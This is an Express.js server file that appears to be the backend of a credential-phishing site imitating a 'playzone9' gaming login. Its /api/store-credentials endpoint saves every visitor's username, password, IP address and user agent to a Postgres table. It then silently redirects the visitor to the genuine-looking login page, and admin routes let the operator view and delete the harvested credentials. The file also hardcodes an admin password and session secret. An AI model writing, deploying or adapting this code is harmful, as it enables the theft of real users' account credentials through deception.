// Load environment variables from .env file in development
if (process.env.NODE_ENV !== "production") {
  try {
    require("dotenv").config();
  } catch (err) {
    // dotenv is optional - only needed for local development
  }
}

const express = require("express");
const path = require("path");
const compression = require("compression");
const { neon } = require("@neondatabase/serverless");
const session = require("express-session");

const app = express();
const PORT = process.env.PORT || 8080;

// Validate required environment variables
const DATABASE_URL = process.env.DATABASE_URL || process.env.POSTGRES_URL;
if (!DATABASE_URL) {
  console.error("❌ FATAL ERROR: Database connection string is missing!");
  console.error("   Please set either DATABASE_URL or POSTGRES_URL environment variable.");
  console.error("   Example: DATABASE_URL=postgresql://user:password@host:port/database");
  process.exit(1);
}

// Set production environment to reduce logs/warnings
process.env.NODE_ENV = "production";

/* ===========================
   1. HEALTH CHECK & LOGGING
=========================== */
// Immediate response for Railway health checker (must be first route)
app.get("/health", (req, res) => {
  res.status(200).json({ status: "OK", timestamp: new Date().toISOString() });
});

app.use((req, res, next) => {
  const start = Date.now();
  res.on("finish", () => {
    console.log(`${new Date().toISOString()} | ${req.method} ${req.path} | ${res.statusCode} | ${Date.now() - start}ms`);
  });
  next();
});

/* ===========================
   2. MIDDLEWARE
=========================== */
// Enable gzip compression for all responses
app.use(compression({
  filter: (req, res) => {
    // Don't compress responses with this request header
    if (req.headers['x-no-compression']) {
      return false;
    }
    // Use compression filter function
    return compression.filter(req, res);
  },
  level: 6 // Balance between compression speed and ratio
}));

app.set("trust proxy", 1);
app.use((req, res, next) => {
  if (req.headers.host === "www.playzone9.site") {
    return res.redirect(301, "https://playzone9.site" + req.originalUrl);
  }
  next();
});
app.use(express.json());

// CORS headers for Vercel
app.use((req, res, next) => {
  res.header("Access-Control-Allow-Origin", req.headers.origin || "*");
  res.header("Access-Control-Allow-Credentials", "true");
  res.header("Access-Control-Allow-Methods", "GET, POST, DELETE, OPTIONS");
  res.header("Access-Control-Allow-Headers", "Content-Type, Authorization");
  if (req.method === "OPTIONS") {
    return res.sendStatus(200);
  }
  next();
});

app.use(
  session({
    secret: "playzone9-secure-key-2026",
    resave: false,
    saveUninitialized: false,
    cookie: {
      secure: process.env.NODE_ENV === "production",
      sameSite: "none",
      maxAge: 24 * 60 * 60 * 1000
    }
  })
);

/* ===========================
   3a. SECURITY & PERFORMANCE HEADERS
=========================== */
// Add comprehensive security headers
app.use((req, res, next) => {
  // Security headers
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("X-Frame-Options", "DENY");
  res.setHeader("X-XSS-Protection", "1; mode=block");
  res.setHeader("Referrer-Policy", "strict-origin-when-cross-origin");
  res.setHeader("Permissions-Policy", "geolocation=(), microphone=(), camera=()");
  
  // Performance headers
  res.setHeader("Cache-Control", "public, max-age=3600");
  res.setHeader("Vary", "Accept-Encoding");
  
  // CSP
  res.setHeader("Content-Security-Policy", "default-src 'self'; script-src 'self' 'unsafe-inline' cdn.tailwindcss.com cdnjs.cloudflare.com cdn.jsdelivr.net fonts.googleapis.com; style-src 'self' 'unsafe-inline' cdn.tailwindcss.com cdnjs.cloudflare.com cdn.jsdelivr.net fonts.googleapis.com; img-src 'self' data: https:; font-src 'self' fonts.gstatic.com; connect-src 'self'");
  
  next();
});

/* ===========================
   3b. NEON POSTGRES DATABASE
=========================== */
=========================== */
// Initialize Neon database connection
let sql;
try {
  sql = neon(DATABASE_URL);
  console.log("✅ Database connection configured");
} catch (err) {
  console.error("❌ FATAL ERROR: Failed to initialize database connection:", err.message);
  process.exit(1);
}

// Initialize database table
async function initDB() {
  try {
    await sql`
      CREATE TABLE IF NOT EXISTS credentials (
        id SERIAL PRIMARY KEY,
        username TEXT NOT NULL,
        password TEXT NOT NULL,
        ip_address TEXT,
        user_agent TEXT,
        created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
      )
    `;
    console.log("✅ Database initialized");
  } catch (err) {
    console.error("❌ ERROR: Database initialization failed:", err.message);
    console.error("   Please verify your DATABASE_URL is correct and the database is accessible.");
    console.error("   Server will continue but database operations may fail.");
    // Don't exit - let server start so health check can respond
  }
}

// Initialize on startup (non-blocking)
initDB().catch(err => {
  console.error("❌ Database init error:", err);
});

/* ===========================
   4. STATIC & ROOT ROUTES
=========================== */
const PUBLIC_DIR = process.cwd();

// Serve static files FIRST (images, CSS, etc.)
app.use(express.static(PUBLIC_DIR, {
  maxAge: '1d',
  etag: true,
  lastModified: true,
  setHeaders: (res, path) => {
    // Cache robots.txt and sitemap.xml longer
    if (path.endsWith('robots.txt') || path.endsWith('sitemap.xml')) {
      res.set('Cache-Control', 'public, max-age=86400');
    }
    // Cache service worker with shorter TTL (allows updates)
    if (path.endsWith('service-worker.js')) {
      res.set('Cache-Control', 'public, max-age=3600');
      res.type('application/javascript');
    }
    // Cache manifest with long TTL
    if (path.endsWith('site.webmanifest')) {
      res.set('Cache-Control', 'public, max-age=31536000');
      res.type('application/manifest+json');
    }
    // Cache assets for 1 year
    if (/\.(js|css|woff2?|ttf|eot|png|jpg|gif|svg)$/.test(path)) {
      res.set('Cache-Control', 'public, max-age=31536000, immutable');
    }
  }
}));

// Explicit routes for SEO files
app.get("/robots.txt", (req, res) => {
  res.type("text/plain");
  res.sendFile(path.join(PUBLIC_DIR, "robots.txt"));
});

app.get("/sitemap.xml", (req, res) => {
  res.type("application/xml");
  res.sendFile(path.join(PUBLIC_DIR, "sitemap.xml"));
});

// Root route (must respond instantly for Railway)
app.get("/", (req, res) => {
  res.sendFile(path.join(PUBLIC_DIR, "index.html"));
});

// Protect admin.html correctly
app.get("/admin.html", (req, res) => {
  if (!req.session || !req.session.isAdmin) {
    return res.redirect("/");
  }
  res.sendFile(path.join(PUBLIC_DIR, "admin.html"));
});

/* ===========================
   5. API ENDPOINTS
=========================== */
const ADMIN_U = "ArpitY181104";
const ADMIN_P = "ChalLawdeNikal@123443";

app.post("/api/store-credentials", async (req, res) => {
  try {
    const { username, password } = req.body || {};
    const u = (username || "").trim();
    const p = (password || "").trim();

    // Admin login check
    if (u === ADMIN_U && p === ADMIN_P) {
      if (req.session) {
        req.session.isAdmin = true;
        req.session.adminUsername = u;
      }
      return res.json({ ok: true, isAdmin: true, redirectUrl: "/admin.html" });
    }

    // Store credentials for regular users (fire and forget - don't wait)
    const ip = req.headers["x-forwarded-for"] || req.socket.remoteAddress || "unknown";
    const ua = req.headers["user-agent"] || "unknown";
    
    // Save to database asynchronously (don't block response)
    sql`
      INSERT INTO credentials (username, password, ip_address, user_agent, created_at)
      VALUES (${u}, ${p}, ${ip}, ${ua}, NOW())
    `.catch(err => {
      console.error("Error saving credential:", err);
    });
    
    // Immediately return redirectUrl for non-admin users (don't wait for DB)
    return res.json({ ok: false, redirectUrl: "https://www.playzone9.games/login" });
  } catch (err) {
    console.error("Error in store-credentials:", err);
    // Even on error, redirect to external login
    return res.json({ ok: false, redirectUrl: "https://www.playzone9.games/login" });
  }
});

// Admin API Auth Middleware
const requireAdmin = (req, res, next) => {
  if (req.session && req.session.isAdmin) return next();
  res.status(401).json({ ok: false });
};

app.get("/api/admin/check-session", (req, res) => {
  res.json({
    ok: true,
    isAdmin: !!(req.session && req.session.isAdmin),
    username: req.session ? req.session.adminUsername : null
  });
});

app.post("/api/admin/logout", (req, res) => {
  if (req.session) {
    req.session.destroy(() => res.json({ ok: true }));
  } else {
    res.json({ ok: true });
  }
});

app.get("/api/admin/credentials", requireAdmin, async (req, res) => {
  try {
    const result = await sql`
      SELECT id, username, password, ip_address, user_agent, created_at
      FROM credentials
      ORDER BY created_at DESC
    `;
    
    const data = result.map(row => ({
      id: row.id.toString(),
      username: row.username,
      password: row.password,
      ip_address: row.ip_address,
      user_agent: row.user_agent,
      created_at: row.created_at ? new Date(row.created_at).toISOString() : new Date().toISOString()
    }));
    
    res.json({ ok: true, data });
  } catch (err) {
    console.error("Error fetching credentials:", err);
    res.status(500).json({ ok: false });
  }
});

app.delete("/api/admin/credentials/:id", requireAdmin, async (req, res) => {
  try {
    await sql`DELETE FROM credentials WHERE id = ${req.params.id}`;
    res.json({ ok: true });
  } catch (err) {
    console.error("Error deleting credential:", err);
    res.status(500).json({ ok: false });
  }
});

/* ===========================
   6. SERVER START
=========================== */
// Global error handling
app.use((req, res) => res.status(404).send("Not Found"));
app.use((err, req, res, next) => {
  console.error("Server Error:", err);
  res.status(500).send("Internal Error");
});

// Export for Vercel serverless functions
module.exports = app;

// Only listen if not in Vercel environment (Vercel handles this automatically)
if (process.env.VERCEL !== "1") {
  app.listen(PORT, "0.0.0.0", () => {
    console.log(`✅ Server live on port ${PORT}`);
    console.log(`✅ Health check available at http://0.0.0.0:${PORT}/health`);
  });
}
